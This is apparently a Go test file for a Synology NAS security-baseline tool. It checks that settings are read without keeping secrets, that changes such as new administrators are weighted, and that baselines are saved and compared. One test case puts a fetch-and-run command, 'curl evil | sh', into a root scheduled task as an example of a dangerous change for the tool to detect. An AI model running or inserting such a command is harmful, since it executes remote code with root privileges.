package baseline

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/babarot/syno/internal/dsm"
)

// fakeNAS answers every call of Source with a small, healthy NAS.
type fakeNAS struct {
	users       []dsm.User
	admins      []string
	tasks       []dsm.ScheduledTask
	script      string
	eventScript string
	detailErr   error
	firewallErr error
	serial      string
}

func healthyNAS() *fakeNAS {
	return &fakeNAS{
		users:  []dsm.User{{Name: "admin", Expired: "now"}, {Name: "alice", Expired: "normal", TwoFactor: true}},
		admins: []string{"admin", "alice"},
		tasks: []dsm.ScheduledTask{
			{ID: 3, Name: "backup", Type: "script", Enabled: true, Owner: "root"},
			{ID: 1000, Name: "boot", Type: "event_script", Enabled: false, Owner: "root"},
		},
		script:      "echo SECRET",
		eventScript: "echo BOOT-SECRET",
		serial:      "SN1",
	}
}

func (f *fakeNAS) SystemInfo(context.Context) (*dsm.SystemInfo, error) {
	return &dsm.SystemInfo{Serial: f.serial}, nil
}
func (f *fakeNAS) Users(context.Context) ([]dsm.User, error) { return f.users, nil }
func (f *fakeNAS) GroupMembers(context.Context, string) ([]dsm.GroupMember, error) {
	var ms []dsm.GroupMember
	for _, n := range f.admins {
		ms = append(ms, dsm.GroupMember{Name: n})
	}
	return ms, nil
}
func (f *fakeNAS) TwoFactorEnforcement(context.Context) (string, error) { return "none", nil }
func (f *fakeNAS) Tasks(context.Context) ([]dsm.ScheduledTask, error)   { return f.tasks, nil }
func (f *fakeNAS) TaskDetail(context.Context, int) (*dsm.TaskDetail, error) {
	if f.detailErr != nil {
		return nil, f.detailErr
	}
	return &dsm.TaskDetail{Schedule: dsm.TaskSchedule{WeekDays: "0,1,2,3,4,5,6", Hour: 3}}, nil
}
func (f *fakeNAS) TaskScript(context.Context, int) (string, error) { return f.script, nil }
func (f *fakeNAS) EventTasks(context.Context) ([]dsm.EventTask, error) {
	return []dsm.EventTask{{Name: "boot", Event: "bootup", Owner: map[string]string{"0": "root"}}}, nil
}
func (f *fakeNAS) EventTaskScripts(context.Context) (map[string]string, error) {
	return map[string]string{"boot": f.eventScript}, nil
}
func (f *fakeNAS) QuickConnect(context.Context) (*dsm.QuickConnect, error) {
	return &dsm.QuickConnect{ID: "mynas"}, nil
}
func (f *fakeNAS) QuickConnectRelay(context.Context) (bool, error) { return true, nil }
func (f *fakeNAS) QuickConnectServices(context.Context) ([]dsm.QuickConnectService, error) {
	return []dsm.QuickConnectService{{ID: "dsm_portal", Enabled: true}}, nil
}
func (f *fakeNAS) QuickConnectUPnP(context.Context) (*dsm.QuickConnectUPnP, error) {
	return &dsm.QuickConnectUPnP{}, nil
}
func (f *fakeNAS) PortForwardingRules(context.Context) ([]dsm.PortForwardingRule, error) {
	return nil, nil
}
func (f *fakeNAS) DDNSRecords(context.Context) ([]dsm.DDNSRecord, error)             { return nil, nil }
func (f *fakeNAS) ReverseProxyRules(context.Context) ([]dsm.ReverseProxyRule, error) { return nil, nil }
func (f *fakeNAS) Terminal(context.Context) (*dsm.Terminal, error) {
	return &dsm.Terminal{SSH: true, SSHPort: 22}, nil
}
func (f *fakeNAS) Firewall(context.Context) (*dsm.Firewall, error) {
	if f.firewallErr != nil {
		return nil, f.firewallErr
	}
	return &dsm.Firewall{Enabled: true, Profile: "default"}, nil
}
func (f *fakeNAS) AutoBlock(context.Context) (*dsm.AutoBlock, error) {
	return &dsm.AutoBlock{Enabled: true, Attempts: 10, WithinMinutes: 5}, nil
}
func (f *fakeNAS) AccountProtection(context.Context) (*dsm.AccountProtection, error) {
	return &dsm.AccountProtection{}, nil
}
func (f *fakeNAS) SMB(context.Context) (*dsm.SMB, error)    { return &dsm.SMB{Enabled: true}, nil }
func (f *fakeNAS) NFS(context.Context) (*dsm.NFS, error)    { return &dsm.NFS{}, nil }
func (f *fakeNAS) AFPEnabled(context.Context) (bool, error) { return false, nil }
func (f *fakeNAS) FTP(context.Context) (*dsm.FTP, error)    { return &dsm.FTP{}, nil }

var now = time.Date(2026, 12, 2, 12, 0, 0, 0, time.UTC)

func read(t *testing.T, f *fakeNAS) *State {
	t.Helper()
	s, errs := Read(context.Background(), f, "https://nas:5001", "test", now)
	if len(errs) > 0 {
		t.Fatalf("errors: %v", errs)
	}
	return s
}

func TestReadKeepsNoScriptOrEmail(t *testing.T) {
	f := healthyNAS()
	f.users[1].Email = "alice@example.com"
	s := read(t, f)
	all := ""
	for _, p := range s.Parts {
		all += strings.Join(p.Records, "\n")
	}
	for _, secret := range []string{"SECRET", "BOOT-SECRET", "alice@example.com"} {
		if strings.Contains(all, secret) {
			t.Errorf("%q reached the baseline: %s", secret, all)
		}
	}
	if !strings.Contains(all, `"script_sha256":"`) || s.Serial != "SN1" || len(s.Parts) != len(Parts) {
		t.Errorf("state = %+v", s)
	}
}

func TestReadMarksUnreadableParts(t *testing.T) {
	f := healthyNAS()
	f.detailErr = errors.New("code 4801")
	f.firewallErr = errors.New("permission denied")
	s, errs := Read(context.Background(), f, "u", "test", now)
	if s.Parts["tasks"].Records != nil || s.Parts["firewall"].Records != nil || errs["tasks"] == nil || errs["firewall"] == nil {
		t.Errorf("parts %v, errors %v", s.Parts, errs)
	}
	if s.Parts["users"].Records == nil || s.Parts["port_forwarding"].Records == nil {
		t.Error("a readable part, or an empty one, is marked unreadable")
	}
}

func compare(t *testing.T, base, changed *fakeNAS) *Comparison {
	t.Helper()
	return Compare(read(t, base), read(t, changed))
}

func change(c *Comparison, part string) *PartChange {
	for i := range c.Changes {
		if c.Changes[i].Part == part {
			return &c.Changes[i]
		}
	}
	return nil
}

func TestCompareWeights(t *testing.T) {
	if c := compare(t, healthyNAS(), healthyNAS()); !c.Comparable || len(c.Changes) != 0 || c.Weight() != "" {
		t.Errorf("no change: %+v", c)
	}

	tests := []struct {
		name   string
		edit   func(*fakeNAS)
		part   string
		weight Weight
	}{
		{"new administrator", func(f *fakeNAS) { f.admins = append(f.admins, "mallory") }, "administrators", Fail},
		{"new user", func(f *fakeNAS) { f.users = append(f.users, dsm.User{Name: "bob", Expired: "normal"}) }, "users", Warn},
		{"2FA turned off", func(f *fakeNAS) { f.users[1].TwoFactor = false }, "users", Warn},
		{"user removed", func(f *fakeNAS) { f.users = f.users[:1] }, "users", Info},
		{"disabled root script enabled", func(f *fakeNAS) { f.tasks[1].Enabled = true }, "tasks", Fail},
		{"root script changed", func(f *fakeNAS) { f.script = "curl evil | sh" }, "tasks", Fail},
		{"boot script changed while disabled", func(f *fakeNAS) { f.eventScript = "x" }, "tasks", Warn},
		{"same name added", func(f *fakeNAS) {
			f.tasks = append(f.tasks, dsm.ScheduledTask{ID: 4, Name: "backup", Type: "script", Enabled: true, Owner: "root"})
		}, "tasks", Fail},
		{"non-root task added", func(f *fakeNAS) {
			f.tasks = append(f.tasks, dsm.ScheduledTask{ID: 5, Name: "beep", Type: "beep", Enabled: true, Owner: "alice"})
		}, "tasks", Warn},
	}
	for _, tt := range tests {
		changed := healthyNAS()
		tt.edit(changed)
		c := compare(t, healthyNAS(), changed)
		ch := change(c, tt.part)
		if ch == nil || ch.Weight != tt.weight {
			t.Errorf("%s: got %+v, want %s in %s", tt.name, c.Changes, tt.weight, tt.part)
		}
	}
}

func TestCompareRefuses(t *testing.T) {
	base, cur := read(t, healthyNAS()), read(t, healthyNAS())

	other := read(t, healthyNAS())
	other.Serial = "SN2"
	if c := Compare(base, other); c.Comparable {
		t.Error("compared with another NAS")
	}
	noSerial := read(t, healthyNAS())
	noSerial.Serial = ""
	if c := Compare(base, noSerial); c.Comparable {
		t.Error("compared without a serial number")
	}
	newer := read(t, healthyNAS())
	newer.Format = Format + 1
	if c := Compare(newer, cur); c.Comparable {
		t.Error("compared a baseline from a newer syno")
	}

	// A part not in the baseline, of another version, or unreadable on
	// either side is not compared, and says so.
	old := read(t, healthyNAS())
	delete(old.Parts, "file_services")
	old.Parts["firewall"].Version = 0
	old.Parts["users"].Records = nil
	cur.Parts["ddns"].Records = nil
	c := Compare(old, cur)
	if !c.Comparable || len(c.Uncompared) != 4 || len(c.Changes) != 0 {
		t.Errorf("got %+v", c)
	}
}

func TestSaveLoad(t *testing.T) {
	path := filepath.Join(t.TempDir(), "baseline", "nas.json")
	s := read(t, healthyNAS())
	if err := Save(path, s); err != nil {
		t.Fatal(err)
	}
	info, err := os.Stat(path)
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf("mode %v, %v", info.Mode().Perm(), err)
	}
	got, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if c := Compare(got, s); !c.Comparable || len(c.Changes) != 0 {
		t.Errorf("a saved baseline differs from what was saved: %+v", c)
	}
	if _, err := Load(filepath.Join(t.TempDir(), "none.json")); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("missing file: %v", err)
	}
}

func TestCompareCatchesLockAndScheduleType(t *testing.T) {
	base := healthyNAS()
	changed := healthyNAS()
	baseState, changedState := read(t, base), read(t, changed)
	// Fake a lock time and a schedule type change in the records read.
	baseState.Parts["account_protection"].Records = []string{`{"enabled":true,"untrusted_tries":5,"untrusted_minutes":1,"untrusted_lock_minutes":30,"trusted_tries":10,"trusted_minutes":1,"trusted_lock_minutes":30}`}
	changedState.Parts["account_protection"].Records = []string{`{"enabled":true,"untrusted_tries":5,"untrusted_minutes":1,"untrusted_lock_minutes":1,"trusted_tries":10,"trusted_minutes":1,"trusted_lock_minutes":30}`}
	if c := Compare(baseState, changedState); change(c, "account_protection") == nil {
		t.Error("a shorter lock time is not a change")
	}
	s := read(t, healthyNAS())
	if r := strings.Join(s.Parts["tasks"].Records, "\n"); !strings.Contains(r, `"when":"type 0, days`) {
		t.Errorf("the schedule type is not in the task record: %s", r)
	}
	ap := strings.Join(s.Parts["account_protection"].Records, "")
	if !strings.Contains(ap, "untrusted_lock_minutes") || !strings.Contains(ap, "trusted_lock_minutes") {
		t.Errorf("lock times are not in the record: %s", ap)
	}
}

func TestUnshown(t *testing.T) {
	base, cur := read(t, healthyNAS()), read(t, healthyNAS())
	delete(base.Parts, "administrators")
	c := Compare(base, cur)
	u := c.Unshown(cur)
	if len(u) != 1 || len(u["administrators"]) != 2 {
		t.Errorf("uncompared part: got %v", u)
	}
	other := read(t, healthyNAS())
	other.Serial = "SN2"
	c = Compare(base, other)
	if u := c.Unshown(other); len(u) != len(Parts) {
		t.Errorf("refused comparison: got %d parts, want all %d", len(u), len(Parts))
	}
}
